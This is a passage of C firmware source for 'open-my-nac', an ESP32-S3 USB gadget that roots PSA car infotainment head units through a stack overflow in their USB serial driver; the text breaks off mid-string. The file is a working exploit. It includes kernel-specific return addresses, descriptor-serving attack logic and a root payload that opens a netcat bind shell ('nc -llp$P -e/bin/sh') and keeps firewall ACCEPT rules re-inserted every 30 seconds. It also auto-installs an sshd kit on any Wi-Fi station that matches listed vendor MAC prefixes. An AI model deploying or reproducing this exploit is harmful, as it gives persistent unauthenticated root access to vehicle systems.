/*
 * SPDX-License-Identifier: GPL-2.0-only
 *
 * Copyright (C) 2026 Ludwig V (ludwig-v)
 *
 * This file is part of open-my-nac.
 * https://github.com/ludwig-v/open-my-nac
 */

/*
 * open-my-nac - root the PSA NAC (Navigation Audio Connectee), the car
 * infotainment head unit, with an ESP32-S3 USB gadget.
 * Original idea and exploit write-up: github.com/jcmfernandes/psa-nac-usbserial-overflow
 *
 * The attack (USB, ep0-only): the NAC's usb_serial_probe() overflows its
 * stack parsing OUR config descriptor - 26 bulk-IN endpoints, the chunk of
 * endpoint #25 lands on the saved LR, and probe returns into the 252-byte
 * blob trailing the last descriptor: call_usermodehelper("/bin/sh",
 * ["sh","-c",CMD]) executed as root. Endpoints 1..25 are inert; no non-ep0
 * endpoint is ever opened. The blob is assembled by nac_builder.c.
 *
 * One-shot arming: linux 3.10 caches the full config-descriptor read, so
 * the geometry lives in cached bytes. The config callback serves the attack
 * descriptor for its first NAC_SERVE_CALLS calls and a benign empty config
 * afterwards, so re-enumeration never re-triggers; `fire` resets the budget
 * and soft-reconnects (DCTL_SDIS) to force a fresh enumeration.
 *
 * Control plane: SoftAP 192.168.4.1 + JSON API + web terminal, optional STA
 * join, TCP proxy (the browser becomes a shell to the NAC). Commands: help,
 * status, fire, helper [addr], install [ip], proxy [ip] [port]|off,
 * sta <ssid> [pass]|off, log clear - anything else goes to the open proxy.
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <errno.h>
#include <time.h>
#include <sys/time.h>

#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/semphr.h"
#include "esp_log.h"
#include "nvs_flash.h"
#include "esp_wifi.h"
#include "esp_event.h"
#include "esp_netif.h"
#include "esp_netif_ip_addr.h"
#include "esp_system.h"
#include "esp_attr.h"
#include "esp_mac.h"          /* MACSTR / MAC2STR */
#include "esp_http_server.h"
#include "esp_ota_ops.h"      /* web OTA: POST /update */
#include "esp_partition.h"
#include "lwip/sockets.h"
#include "tusb.h"
#include "tinyusb.h"
#include "tinyusb_default_config.h"
#include "nac_builder.h"
#include "driver/gpio.h"
#include "led_strip.h"       /* WS2812 status LED */

/* snprintf("%s") into fixed buffers is deliberate truncation-by-design all
 * over this file; GCC 13 escalates it to an error under -Werror=all */
#pragma GCC diagnostic ignored "-Wformat-truncation"

/* ================= configuration ================= */

#define NAC_AP_SSID        "OPEN-MY-NAC"
#define NAC_AP_PASS        "openmynac"
#define NAC_INSTALL_TRIES      3     /* full shell sessions per install (light retry) */
#define NAC_SEND_STALL_MS    20000   /* send progress stall budget before retrying  */
/* ---- fleet preset: compile-time defaults of a fresh card (NVS empty) ----
 * NVS always wins once set, and reflash does not clear it: the preset only
 * chooses what ships in each bin. CMake injects NAC_PRESET from the
 * environment; tools/build_presets.cmd builds all three:
 *   0 -> open-my-nac-aio2.bin   fw 1.6.0-aio2  AIO Wave 2 helper
 *   1 -> open-my-nac-wave1.bin  fw 1.6.0-w1    Wave 1 (ps-111011)
 *   2 -> open-my-nac.bin        fw 1.6.0       default (Wave 2 + Wave 3/4)
 * Every preset serves combo 0 (3.10.17-rt12, int-IN) first: Wave 2 units
 * fire on the first enumeration; the 3.10.53-rt56 units are inert there and
 * the install cycle retries combo 1 (bulk-IN) seconds later on the same
 * contact, so one card covers both families. Presets differ by the
 * per-build constants only:
 *   aio2:  helper4 = 0x4003e7a0 (AIO wave 2 kernel, base 0x40008000)
 *   wave1: eps 19 + helper17 = 0x40041114 (ps-111011, LR = int-IN slot 18)
 * Combo geometry: wave2 ko LR = int-IN slot 17 (eps 18); rt56 ko LR =
 * bulk-IN slot 25 (eps 26). Helpers are per kernel build. */
#ifndef NAC_PRESET
#define NAC_PRESET 2
#endif
#if NAC_PRESET == 0
#define NAC_COMBO_DEF      0
#define NAC_HELPER_DEF     0x4003e7a0u   /* combo 1: AIO wave 2 kernel (3.10.53-rt56) */
#define NAC_HELPER_DEF17   0x40037f64u   /* combo 0: wave2 kernel (3.10.17-rt12) */
#define NAC_EPS_DEF        18
#define NAC_EPS4_DEF       26
#define NAC_FW_VERSION     "1.6.0-aio2"
#elif NAC_PRESET == 1
#define NAC_COMBO_DEF      0
#define NAC_HELPER_DEF17   0x40041114u   /* combo 0: wave1 kernel (3.10.17-ps-111011-rt12) */
#define NAC_HELPER_DEF     0x8003e7c0u   /* combo 1: std wave 3/4 kernel */
#define NAC_EPS_DEF        19            /* wave1 ko: LR = int-IN slot 18 */
#define NAC_EPS4_DEF       26
#define NAC_FW_VERSION     "1.6.0-w1"
#else
#define NAC_COMBO_DEF      0
#define NAC_HELPER_DEF     0x8003e7c0u   /* combo 1: std wave 3/4 kernel (3.10.53-rt56) */
#define NAC_HELPER_DEF17   0x40037f64u   /* combo 0: wave2 kernel (3.10.17-rt12) */
#define NAC_EPS_DEF        18
#define NAC_EPS4_DEF       26
#define NAC_FW_VERSION     "1.6.0"
#endif
/* Built-in payload, single for all families: opens :31337 through the vendor
 * firewall and keeps it open with a self-healing loop that re-inserts the
 * ACCEPT rules at HEAD of INPUT/OUTPUT every 30 s (inserted rules are evaluated
 * before the policy, so policy-DROP units are covered too). ~147 B: fits both
 * stream-first combos. */
#define NAC_CMD     "P=31337;nc -llp$P -e/bin/sh&while :;do" \
                    " iptables -I INPUT -p tcp --dport $P -j ACCEPT;" \
                    "iptables -I OUTPUT -p tcp --sport $P -j ACCEPT;sleep 30;done&"
#define NAC_SERVE_CALLS    2             /* config-cb serve budget */
#define NAC_WIFI_TX_025DBM 68            /* 17 dBm: bus-powered peaks */
#define NAC_LOG_LINES      200
#define NAC_LOG_TEXT       128

/* ================= reset-reason persistence =================
 * RTC slow memory survives soft resets: boot counter + reset reason are
 * recorded here so status can say why the previous run died. */
#define RTCB_MAGIC 0x4E414331u
RTC_NOINIT_ATTR static struct {
    uint32_t magic;
    uint32_t boots;         /* boots including the current one */
    uint8_t  prev_reason;   /* reset reason of the PREVIOUS boot */
    uint8_t  _pad[3];
} s_rtcboot;

static uint32_t          s_boot_n;
static esp_reset_reason_t s_reason_now, s_reason_prev;

static const char *reset_reason_str(esp_reset_reason_t r)
{
    switch (r) {
        case ESP_RST_POWERON:   return "poweron";
        case ESP_RST_BROWNOUT:  return "BROWNOUT";
        case ESP_RST_PANIC:     return "PANIC";
#ifdef ESP_RST_CPU_LOCKUP
        case ESP_RST_CPU_LOCKUP:return "CPU-LOCKUP (panic)";
#endif
        case ESP_RST_TASK_WDT:  return "task-watchdog";
        case ESP_RST_INT_WDT:   return "int-watchdog";
        case ESP_RST_WDT:       return "other-watchdog";
        case ESP_RST_DEEPSLEEP: return "deepsleep";
        case ESP_RST_SW:        return "software";
        case ESP_RST_EXT:       return "external/reset-pin";
        default:                return "unknown/other";
    }
}

#define NLOG(fmt, ...) ESP_LOGI("nac", fmt, ##__VA_ARGS__)

static const char *boot_slot(void)
{
    const esp_partition_t *bp = esp_ota_get_boot_partition();
    return bp ? bp->label : "?";
}

/* dwc2 soft connect/disconnect (TU_ATTR_WEAK in dcd.h, which lives in the
 * component's private include dir - declare locally) */
void dcd_connect(uint8_t rhport);
void dcd_disconnect(uint8_t rhport);

/* ================= blob state ================= */

static uint8_t    g_blob[NAC_BLOB_MAX];
static nac_blob_t g_view;
static uint32_t   g_helper = NAC_HELPER_DEF17; /* combo-0 helper (NVS)   */
static uint32_t   g_helper4 = NAC_HELPER_DEF;  /* combo-1 helper (NVS)   */
static unsigned   g_nac_eps4 = NAC_EPS4_DEF;   /* combo-1 endpoint count    */
/* mono-firmware: served blob combo. 0 = kernel 3.10.17-rt12 ko (int-IN),
 * 1 = kernel 3.10.53-rt56 ko (bulk-IN). install_task cycles 3_10_17 first
 * then 3_10_53 (fixed order: combo 0 is the safe first probe on both
 * families); NVS "combo" holds the served blob - set by the 'family'
 * command or the fleet preset. */
static int        g_combo = NAC_COMBO_DEF;
static unsigned   g_nac_eps = NAC_EPS_DEF;

/* benign config: 9 bytes, zero interfaces (re-enumeration park);
 * bmAttributes 0xA0 keeps the remote-wakeup capability across the park */
static uint8_t const benign_cfg[] = { 9, 2, 9, 0, 0, 1, 0, 0xA0, 50 };
/* fallback device descriptor (plain PL2303 shape) used until the exploit blob
 * is built - returning NULL here makes tinyusb assert -> host PANIC loop */
static uint8_t const benign_dev[] = { 18, 1, 0x00, 0x02, 0, 0, 0, 64,
    0x7b, 0x06, 0x03, 0x23, 0x00, 0x06, 1, 2, 3, 1 };
/* empty string descriptor */
static uint8_t const empty_str[]  = { 2, 3 };

/* ================= log ring ================= */

static char             g_log[NAC_LOG_LINES][NAC_LOG_TEXT];
static volatile uint32_t g_log_w;
static SemaphoreHandle_t g_log_mx;
static vprintf_like_t    g_prev_log;

/* drop CSI/SGR escape sequences and stray \r (ESP_LOG colors, telnet-isms) */
static void txt_clean(char *s)
{
    char *r = s, *w = s;
    while (*r) {
        if ((unsigned char) r[0] == 0x1b && r[1] == '[') {
            char *p = r + 2;
            while (*p && ((unsigned char) *p < 0x40 || (unsigned char) *p > 0x7e)) p++;
            if (*p) p++;                     /* the final byte */
            r = p;
            continue;
        }
        if (*r != '\r') *w++ = *r++;
        else            r++;
    }
    *w = 0;
}

static void ring_push(const char *line)
{
    if (!*line) return;
    /* drop esp_wifi tag noise from the ring: the UI is a terminal, not a monitor.
       Continuation lines of multi-line wifi logs carry no tag - filter their
       known shapes too (ADDBA/DELBA, station leave/join, state transitions). */
    if (strstr(line, "wifi:")) return;
    if (!strncmp(line, "<ba-", 4) || !strncmp(line, "station:", 8) ||
        !strncmp(line, "new:<", 5)  || !strncmp(line, "old:<", 5)) return;
    /* human-friendly timing: rewrite the ESP-IDF "(uptime ms)" prefix into
     * seconds, e.g. "I (53641) nac:" -> "I (53.6s) nac:". UART keeps raw. */
    char stamp[20];
    const char *rest = NULL;
    if (strchr("IDWEV", line[0]) && line[1] == ' ' && line[2] == '(') {
        unsigned ms = 0;
        const char *q = line + 3;
        while (*q >= '0' && *q <= '9') ms = ms * 10u + (unsigned)(*q++ - '0');
        if (q > line + 3 && *q == ')') {
            snprintf(stamp, sizeof stamp, "%c (%u.%us)", line[0],
                     ms / 1000u, (ms / 100u) % 10u);
            rest = q + 1;
        }
    }
    if (!g_log_mx) return;
    xSemaphoreTake(g_log_mx, portMAX_DELAY);
    if (rest) snprintf(g_log[g_log_w % NAC_LOG_LINES], NAC_LOG_TEXT, "%s%s", stamp, rest);
    else      snprintf(g_log[g_log_w % NAC_LOG_LINES], NAC_LOG_TEXT, "%s", line);
    g_log_w++;
    xSemaphoreGive(g_log_mx);
}

static int log_vprintf(const char *fmt, va_list ap)
{
    va_list ap2;
    char tmp[256];            /* keep small: this also runs on the system-event task stack */
    va_copy(ap2, ap);
    vsnprintf(tmp, sizeof tmp, fmt, ap);
    va_end(ap);
    txt_clean(tmp);                          /* ring keeps clean text; UART keeps the raw ANSI original */
    for (char *ln = tmp; ln;) {        /* one ring slot per line */
        char *nl = strchr(ln, '\n');
        if (nl) *nl = 0;
        ring_push(ln);
        ln = nl ? nl + 1 : NULL;
    }
    if (g_prev_log) g_prev_log(fmt, ap2);
    va_end(ap2);
    return 0;
}

/* ================= USB gadget callbacks ================= */

static volatile uint32_t s_cfg_cb_calls;
static volatile bool     s_mounted;
static volatile bool     s_suspended;

uint8_t const *tud_descriptor_device_cb(void)
{
    return g_view.dev ? (uint8_t const *)g_view.dev : benign_dev;
}

uint8_t const *tud_descriptor_configuration_cb(uint8_t index)
{
    (void) index;
    uint32_t n = s_cfg_cb_calls++;
    /* serve the attack blob on every config request: the host's EP0 read
       window varies per enumeration; retrying until one read carries the whole
       blob is what makes the overflow fire */
    if (g_view.cfg) {
        NLOG("cfg cb#%u: ATTACK cfg (%u B) - serving", (unsigned) n,
             (unsigned) g_view.cfg_len);
        return g_view.cfg;
    }
    return benign_cfg;
}

/* EP0 measurement hook (called from patched usbd.c on every data-stage step) */
void tud_omn_xfer_log(uint16_t total, uint16_t wlen, uint8_t breq)
{
    NLOG("ep0: req=0x%02x wLength=%u delivered=%u", breq, (unsigned) wlen,
         (unsigned) total);
}

uint16_t const *tud_descriptor_string_cb(uint8_t index, uint16_t langid)
{
    (void) index;
    (void) langid;
    return (uint16_t const *) empty_str;
}

void tud_mount_cb(void)  { s_mounted = true;  NLOG("USB mounted"); }
void tud_umount_cb(void) { s_mounted = false; NLOG("USB unmounted"); }
void tud_suspend_cb(bool remote_wakeup_en)
{ (void) remote_wakeup_en; s_suspended = true;  NLOG("USB suspended"); }
void tud_resume_cb(void) { s_suspended = false; NLOG("USB resumed"); }

/* ================= payload selection ================= */

/* NVS: the helper address persists across reboots */
static void helper_nvs_save(uint32_t helper)
{
    nvs_handle_t h;
    esp_err_t e = nvs_open("openmy", NVS_READWRITE, &h);
    if (e != ESP_OK) {
        NLOG("nvs: open RW failed: %s", esp_err_to_name(e));
        return;
    }
    e  = nvs_set_u32(h, "helper", helper);
    e |= nvs_set_u32(h, "helper4", g_helper4);
    e |= nvs_set_u32(h, "epsi", g_nac_eps);   /* combo 0 (3.10.17-rt12) eps */
    e |= nvs_set_u32(h, "eps4", g_nac_eps4);  /* combo 1 (3.10.53-rt56) eps */
    e |= nvs_commit(h);
    nvs_close(h);
    if (e != ESP_OK) NLOG("nvs: helper save FAILED: %s", esp_err_to_name(e));
}

/* build the built-in payload into g_blob + split cfg/dev views.
 * The combo decides chunk type + eps + helper: the 3.10.17-rt12 ko routes
 * interrupt-IN chunks to its INT-IN table (sp+136, LR slot 17) and uses the
 * NVS helper; the 3.10.53-rt56 ko routes bulk-IN chunks to its bulk-IN table
 * (sp+104, LR slot 25) and uses the built-in helper. */
static const char *payload_build(void)
{
    /* one self-healing payload for both combos (see NAC_CMD) */
    uint32_t helper = g_combo ? g_helper4 : g_helper;
    unsigned eps    = g_combo ? g_nac_eps4     : g_nac_eps;
    unsigned type   = g_combo ? 2u /* bulk-IN */ : 3u /* int-IN  */;
    const char *err = nac_build(NAC_CMD, helper, eps, type,
                                g_blob, sizeof g_blob);
    if (err)
        return err;                       /* g_blob untouched on failure */
    size_t total = (size_t) (g_blob[6] | (g_blob[7] << 8));
    nac_view(&g_view, g_blob, total + 22);
    return NULL;
}

/* fire = reset serve budget + force re-enumeration: wake if suspended,
 * disconnect ~1 s, reconnect, wait for the host to request a config;
 * retry 4x. A hub thread wedged on a device lock needs an NAC reboot. */
static void nac_fire(void)
{
    s_cfg_cb_calls = 0;
    NLOG("fire: serve budget reset - re-enumerating");
    for (int att = 1; att <= 4; att++) {
        if (s_suspended) {
            NLOG("fire: port suspended - remote wakeup (try %d)", att);
            tud_remote_wakeup();
            vTaskDelay(pdMS_TO_TICKS(700));
        }
        dcd_disconnect(0);
        vTaskDelay(pdMS_TO_TICKS(900));
        dcd_connect(0);
        for (int w = 0; w < 14 && s_cfg_cb_calls == 0; w++)
            vTaskDelay(pdMS_TO_TICKS(250));
        if (s_cfg_cb_calls != 0) {
            NLOG("fire: re-enumerated (try %d, %u cfg cb)", att,
                 (unsigned) s_cfg_cb_calls);
            return;
        }
        NLOG("fire: try %d - no config request from the host", att);
    }
    NLOG("fire: no re-enumeration after 4 tries - host port asleep or the"
         " hub thread wedged (khubd stuck in usb_disconnect on a leaked"
         " device lock); reboot the NAC or power-cycle the S3");
}

/* ============ install over telnet - embedded sshd kit ============
 * fire payload -> connect <ip>:31337 -> stream the embedded kit as a base64
 * heredoc -> tar x (arch auto-picked) -> passwd/service/firewall/profile
 * fixes -> restart ssh.  Streamed out of flash: no big malloc, no PSRAM. */

typedef enum { INST_IDLE = 0, INST_RUNNING, INST_DONE, INST_FAIL } inst_state_t;

static volatile bool g_sta_on;   /* set by the STA wifi event handler */

static volatile inst_state_t g_inst = INST_IDLE;
static char g_inst_step[44] = "idle";
static char g_inst_nac[46]  = "";
static char g_nac_arch[12]  = "";   /* loader family detected on the last install  */
static char g_nac_kernel[48] = "";  /* uname -r of the last installed NAC          */

/* NAC presence: the first AP station whose MAC matches the OUI table is
 * THE NAC; g_nac_ip keeps its last value across drops. */
static uint8_t       g_nac_mac[6];
static bool          g_nac_mac_set;
static char          g_nac_ip[46];
static volatile bool g_nac_on;

/* auto-install: a station with a NAC OUI joins + gets a DHCP lease -> run
 * the install against that IP, once per boot; `auto on|off` toggles.
 * OUI set: AUMOVIO (Continental spin-off) + NXP/Freescale blocks from the
 * IEEE OUI registry. */
static const uint8_t g_nac_ouis[][3] = {
/* ---- Continental / AUMOVIO blocks (IEEE OUI registry) ---- */
    { 0x9c, 0x28, 0xbf },    { 0xac, 0xc3, 0x58 },    { 0x00, 0x1e, 0xae },    { 0x00, 0x54, 0xaf },    { 0x18, 0x4c, 0xae },    { 0x20, 0xad, 0x56 },    { 0x24, 0x08, 0x5d },    { 0x34, 0x22, 0xcf },    { 0x40, 0x82, 0x56 },    { 0x40, 0x85, 0x56 },    { 0x44, 0x20, 0x63 },    { 0x8c, 0x5f, 0x48 },    { 0xb4, 0xdd, 0xd0 },    { 0xd4, 0x00, 0xca },    { 0xd4, 0x94, 0xfb },    { 0xe4, 0x12, 0x26 },    { 0xe4, 0x1e, 0x33 },    { 0xf0, 0x30, 0x12 },           /* f03012  AUMOVIO Autonomous Mobility Germany GmbH */

/* ---- NXP / Freescale blocks (IEEE OUI registry) ---- */
    { 0x00, 0x04, 0x9f },    { 0x00, 0x60, 0x37 },    { 0x04, 0xce, 0x7e },    { 0x04, 0xce, 0xd8 },    { 0x0c, 0x51, 0x41 },    { 0x10, 0x96, 0x1d },    { 0x10, 0xcb, 0x33 },    { 0x10, 0xed, 0xc8 },    { 0x14, 0x4f, 0xf0 },    { 0x1c, 0x04, 0x60 },    { 0x20, 0x8b, 0xd1 },    { 0x24, 0x1f, 0x49 },    { 0x28, 0xb2, 0x0b },    { 0x34, 0x3c, 0x30 },    { 0x34, 0xe1, 0xd7 },    { 0x38, 0xb9, 0xaf },    { 0x40, 0x03, 0x26 },    { 0x40, 0xee, 0xbe },    { 0x44, 0xd4, 0x65 },    { 0x48, 0x68, 0xc6 },    { 0x48, 0x77, 0x06 },    { 0x4c, 0xd4, 0xb1 },    { 0x50, 0xc1, 0xf0 },    { 0x54, 0x27, 0x8d },    { 0x5c, 0x61, 0x52 },    { 0x5c, 0xe6, 0x74 },    { 0x60, 0x04, 0x5c },    { 0x68, 0x58, 0x92 },    { 0x68, 0x5e, 0xdf },    { 0x68, 0x86, 0xe0 },    { 0x80, 0x4c, 0x5d },    { 0x80, 0xfb, 0xf1 },    { 0x84, 0xf1, 0xf7 },    { 0x88, 0xb9, 0xb8 },    { 0x94, 0x0e, 0x2a },    { 0x98, 0xe7, 0xd5 },    { 0x9c, 0x02, 0x13 },    { 0x9c, 0xdf, 0xb3 },    { 0xa8, 0xf8, 0xc9 },    { 0xac, 0x3b, 0x96 },    { 0xac, 0x9a, 0x22 },    { 0xac, 0xf9, 0x32 },    { 0xb0, 0x52, 0x46 },    { 0xb4, 0x3d, 0x6b },    { 0xb8, 0x7c, 0x6f },    { 0xbc, 0xb4, 0xfd },    { 0xc0, 0x95, 0xda },    { 0xc4, 0x7d, 0xa8 },    { 0xd0, 0xb6, 0x46 },    { 0xd0, 0xea, 0x30 },    { 0xd4, 0x19, 0xf6 },    { 0xdc, 0xcd, 0x66 },    { 0xe0, 0x51, 0x24 },    { 0xf4, 0x63, 0x5a },    { 0xfc, 0x8f, 0xa4 },           /* fc8fa4  NXP Semiconductors Taiwan Ltd. */
};
#define NAC_OUI_COUNT ((int)(sizeof g_nac_ouis / sizeof g_nac_ouis[0]))

static bool g_auto = true;
static bool g_auto_fired;
static void auto_install_maybe(const uint8_t *mac, const esp_ip4_addr_t *ip);

#if defined(__GNUC__) || defined(__clang__)
extern const uint8_t _binary_nac_ssh_tar_start[] asm("_binary_nac_ssh_tar_start");
extern const uint8_t _binary_nac_ssh_tar_end[]   asm("_binary_nac_ssh_tar_end");
#else
extern const uint8_t _binary_nac_ssh_tar_start[];
extern const uint8_t _binary_nac_ssh_tar_end[];
#endif
#define NAC_KIT_LEN ((size_t)((uintptr_t)_binary_nac_ssh_tar_end - \
                              (uintptr_t)_binary_nac_ssh_tar_start))

static void proxy_open(const char *ip, int port);   /* fwd: install_task */

/* ================= LED status =================
 * One LED tells the mission state:
 *   off            no NAC around
 *   green pulse    NAC joined the AP, waiting (auto-install armed)
 *   orange blink   install running
 *   solid green    SSH active (inst done)
 *   solid red      install failed
 * WS2812 on GPIO48 by default (the S3 devkit addressable LED); `led gpio <n>`
 * switches to a plain LED, everything persists in NVS. */

typedef enum { LEDT_WS2812 = 0, LEDT_GPIO = 1 } led_type_t;

static led_type_t         s_led_type = LEDT_WS2812;
static int                s_led_gpio = 48;
static int                s_led_mode = -1;   /* -1 auto, 0 off, 1 on, 2 blink */
static led_strip_handle_t s_led      = NULL;
static TickType_t         s_led_flash;       /* boot-flash deadline */

static void led_write(int r, int g, int b)
{
    if (s_led) {
        led_strip_set_pixel(s_led, 0, (uint32_t) r, (uint32_t) g, (uint32_t) b);
        led_strip_refresh(s_led);
    } else {
        gpio_set_level(s_led_gpio, (r | g | b) ? 1 : 0);
    }
}

static void led_hw(void)
{
    if (s_led) { led_strip_del(s_led); s_led = NULL; }
    if (s_led_type == LEDT_WS2812) {
        led_strip_config_t sc = {
            .strip_gpio_num = s_led_gpio,
            .max_leds       = 1,
            .led_model      = LED_MODEL_WS2812,
        };
        led_strip_rmt_config_t rc = {/* led_strip 2.x: the GRB byte order comes from led_model */
            .clk_src           = RMT_CLK_SRC_DEFAULT,
            .resolution_hz     = 10 * 1000 * 1000,
            .mem_block_symbols = 48,
        };
        if (led_strip_new_rmt_device(&sc, &rc, &s_led) != ESP_OK) s_led = NULL;
    }
    if (!s_led) {                    /* plain LED - or the WS2812 fallback.
                                      * On the WS2812 path the RMT OWNS the
                                      * pin: a gpio_config here pulls GPIO48
                                      * back off the GPIO matrix and the
                                      * strip stays dark forever. */
        gpio_config_t gc = { .pin_bit_mask = 1ULL << s_led_gpio,
                             .mode = GPIO_MODE_OUTPUT };
        gpio_config(&gc);
    }
}

static int s_led_lr = -1, s_led_lg = -1, s_led_lb = -1;

static void led_task(void *arg)
{
    (void) arg;
    uint32_t t = 0;
    for (;;) {
        int r = 0, g = 0, b = 0;
        if (xTaskGetTickCount() < s_led_flash) { g = 90; }              /* boot flash */
        else if (s_led_mode == 0)              { }                      /* manual off */
        else if (s_led_mode == 1)              { g = 140; }             /* manual on  */
        else if (s_led_mode == 2)              { if ((t >> 3) & 1) g = 140; }
        else if (g_inst == INST_RUNNING)       { if ((t >> 3) & 1) { r = 190; g = 110; } }
        else if (g_inst == INST_DONE)          { g = 170; }
        else if (g_inst == INST_FAIL)          { r = 190; }
        else if (g_nac_on) {                                             /* 2.6 s pulse */
            uint32_t ph = (t >> 2) & 63;
            g = (ph < 32) ? (int) ph * 5 : (int) (63 - ph) * 5;
        }
        if (r != s_led_lr || g != s_led_lg || b != s_led_lb) {
            led_write(r, g, b);/* write-on-change: no pointless RMT transmits */
            s_led_lr = r; s_led_lg = g; s_led_lb = b;
        }
        t++;
        vTaskDelay(pdMS_TO_TICKS(40));
    }
}

static const char *led_mode_str(void)
{
    return s_led_mode < 0 ? "auto" : s_led_mode == 0 ? "off"
         : s_led_mode == 1 ? "on" : "blink";
}

static void led_nvs_save(void)
{
    nvs_handle_t h;
    if (nvs_open("openmy", NVS_READWRITE, &h) == ESP_OK) {
        nvs_set_u8 (h, "ledm", (uint8_t) (s_led_mode < 0 ? 255 : s_led_mode));
        nvs_set_u8 (h, "ledt", (uint8_t) s_led_type);
        nvs_set_u16(h, "ledg", (uint16_t) s_led_gpio);
        nvs_commit(h); nvs_close(h);
    }
}

static void led_init(void)
{
    nvs_handle_t h;
    if (nvs_open("openmy", NVS_READONLY, &h) == ESP_OK) {
        uint8_t m = 255, ty = 0; uint16_t gp = 48;
        if (nvs_get_u8(h, "ledm", &m)  == ESP_OK) s_led_mode = (m == 255) ? -1 : (int) m;
        if (nvs_get_u8(h, "ledt", &ty) == ESP_OK) s_led_type = (led_type_t) ty;
        if (nvs_get_u16(h, "ledg", &gp) == ESP_OK && gp <= 48) s_led_gpio = gp;
        nvs_close(h);
    }
    led_hw();
    s_led_flash = xTaskGetTickCount() + pdMS_TO_TICKS(600);
    xTaskCreate(led_task, "led", 6144, NULL, 3, NULL);   /* RMT refresh + ISR frames need the slack */
    NLOG("led: %s gpio %d (%s)", s_led_type == LEDT_WS2812 ? "ws2812" : "gpio",
         s_led_gpio, led_mode_str());
}

static void inst_set_step(const char *s)
{
    snprintf(g_inst_step, sizeof g_inst_step, "%s", s);
}

static const char *inst_state_str(void)
{
    switch (g_inst) {
        case INST_RUNNING: return "running";
        case INST_DONE:    return "done";
        case INST_FAIL:    return "fail";
        default:           return "idle";
    }
}

static const char B64T[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

/* Send the whole buffer on a non-blocking socket with a stall deadline: EAGAIN
 * is patient while bytes are accepted, but NAC_SEND_STALL_MS without any
 * progress fails the send instead of hanging forever. */
static int inst_send_all(int s, const char *b, size_t n)
{
    size_t off = 0;
    TickType_t last = xTaskGetTickCount();
    while (off < n) {
        int k = send(s, b + off, n - off, 0);
        if (k < 0) {
            if (errno == EAGAIN || errno == EWOULDBLOCK || errno == EINTR) {
                if (xTaskGetTickCount() - last > pdMS_TO_TICKS(NAC_SEND_STALL_MS)) {
                    NLOG("send: stalled >%d ms at %u/%u B", NAC_SEND_STALL_MS,
                         (unsigned) off, (unsigned) n);
                    return -1;
                }
                vTaskDelay(pdMS_TO_TICKS(25));
                continue;
            }
            return -1;
        }
        if (k == 0) return -1;
        off += (size_t) k;
        last = xTaskGetTickCount();
    }
    return 0;
}

/* wait up to timeout_ms for `needle` in the stream; transcript (capped) to
 * out/NUL-terminated. 1 when found. A 32-byte rolling carry bridges recvs
 * that split the needle. */
static int inst_wait_for(int s, const char *needle, int timeout_ms,
                         char *out, size_t outcap, size_t *outlen)
{
    char tmp[512], view[600], prev[32];
    int  prevn = 0, rerr = 0;
    size_t total = 0;
    long dl = xTaskGetTickCount() + pdMS_TO_TICKS(timeout_ms);
    for (;;) {
        fd_set rs; struct timeval tv = { 0, 250000 };
        FD_ZERO(&rs); FD_SET(s, &rs);
        if (select(s + 1, &rs, NULL, NULL, &tv) > 0) {
            int n = recv(s, tmp, sizeof tmp, 0);
/* only n==0 is a true EOF; lwIP can hand back a spurious readable +
 * recv<0 - keep waiting through those */
            if (n == 0) { NLOG("wait_for: EOF after %u B", (unsigned) total); break; }
            if (n < 0) {
                if (rerr == 0 || (rerr % 16) == 0)
                    NLOG("wait_for: recv %d errno %d", n, errno);
                vTaskDelay(pdMS_TO_TICKS(40));
                continue;
            }
            if (total + (size_t) n < outcap) {
                memcpy(out + total, tmp, (size_t) n);
                total += (size_t) n;
            }
            int pn = prevn < (int) sizeof prev ? prevn : (int) sizeof prev;
            memcpy(view, prev, (size_t) pn);
            memcpy(view + pn, tmp, (size_t) n);
            view[pn + n] = 0;
            if (strstr(view, needle)) break;
            int have = pn + n;
            int start = have > 32 ? have - 32 : 0;
            memcpy(prev, view + start, (size_t)(have - start));
            prevn = have - start;
        }
        if (xTaskGetTickCount() > (TickType_t) dl) {
            NLOG("wait_for: deadline after %u B", (unsigned) total);
            break;
        }
    }
    *outlen = total;
    if (total < outcap) out[total] = 0; else out[outcap - 1] = 0;
    return strstr(out, needle) != NULL;
}

/* heredoc-upload the embedded kit: base64 -d > /tmp/nac-kit.tar <<'NACEOF' */
static int inst_upload_kit(int s)
{
    const uint8_t *kit = _binary_nac_ssh_tar_start;
    char line[80];
    unsigned v = 0;
    int nb = 0, col = 0, oo = 0;
    uint32_t chunks = 0;
    const char *hdr = "base64 -d > /tmp/nac-kit.tar <<'NACEOF'\n";
    if (inst_send_all(s, hdr, strlen(hdr))) return -1;
    for (size_t i = 0; i < NAC_KIT_LEN; i++) {
        v = (v << 8) | kit[i];
        nb++;
        if (nb == 3) {
            line[oo++] = B64T[(v >> 18) & 63];
            line[oo++] = B64T[(v >> 12) & 63];
            line[oo++] = B64T[(v >> 6)  & 63];
            line[oo++] = B64T[v & 63];
            nb = 0;
        }
        col += 2;
        if (col == 76) {
            line[oo++] = '\n';
            col = 0;
            if (inst_send_all(s, line, (size_t) oo)) return -1;
            oo = 0;
            if ((++chunks & 63) == 0) vTaskDelay(1);   /* ~2.4 KB per tick-ish */
        }
    }
    if (nb == 1) {
        line[oo++] = B64T[(v >> 2) & 63];
        line[oo++] = B64T[(v & 3) << 4];
        line[oo++] = '='; line[oo++] = '=';
    } else if (nb == 2) {
        line[oo++] = B64T[(v >> 10) & 63];
        line[oo++] = B64T[(v >> 4)  & 63];
        line[oo++] = B64T[(v & 15) << 2];
        line[oo++] = '=';
    }
    if (col > 0) line[oo++] = '\n';
    if (oo && inst_send_all(s, line, (size_t) oo)) return -1;
    const char *end = "NACEOF\n";
    return inst_send_all(s, end, strlen(end));
}

/* post-upload script: extract + configure + gate on sshd -t + restart ssh */
static const char INST_TAIL[] =
/* multi-arch kit: extract to staging, pick the family matching the
 * NAC's own ELF interpreter (PT_INTERP of /bin/sh) */
    "K=/tmp/.nacpkg; rm -rf $K; mkdir -p $K /usr/bin /etc/ssh /etc/systemd/system; "
    "tar xf /tmp/nac-kit.tar -C $K; "
    "A=ld-linux; grep -ao ld-linux-armhf.so /bin/sh >/dev/null 2>&1 && A=armhf; "
    "cp -a $K/$A/usr/bin/* /usr/bin/ 2>/dev/null || cp -a $K/usr/bin/* /usr/bin/; "
